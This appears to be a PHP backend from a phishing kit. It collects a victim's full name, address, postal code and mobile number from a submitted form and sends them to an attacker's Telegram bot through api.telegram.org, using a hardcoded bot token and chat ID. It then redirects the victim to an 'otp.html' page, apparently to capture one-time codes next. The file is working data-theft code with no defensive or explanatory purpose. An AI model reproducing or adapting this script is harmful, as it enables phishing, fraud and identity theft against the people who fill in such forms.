<?php
$message .= "Full_Name   : ".$_POST['Full_Name']."\n";
$message .= "Address   : ".$_POST['Address']."\n";
$message .= "Zip_Postal   : ".$_POST['Zip_Postal']."\n";
$message .= "mobile   : ".$_POST['mobile']."\n";

// IMPORTANT VARIABLE MUST BE CHANGED FOR TELEGRAM


$token = "7628274621:AAGyPfKXtwh-zl2EYdQvD7EFrac8HZ2z8lk";
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=7378155762&text=" . urlencode($message)."" );

header("Location: otp.html");

?>
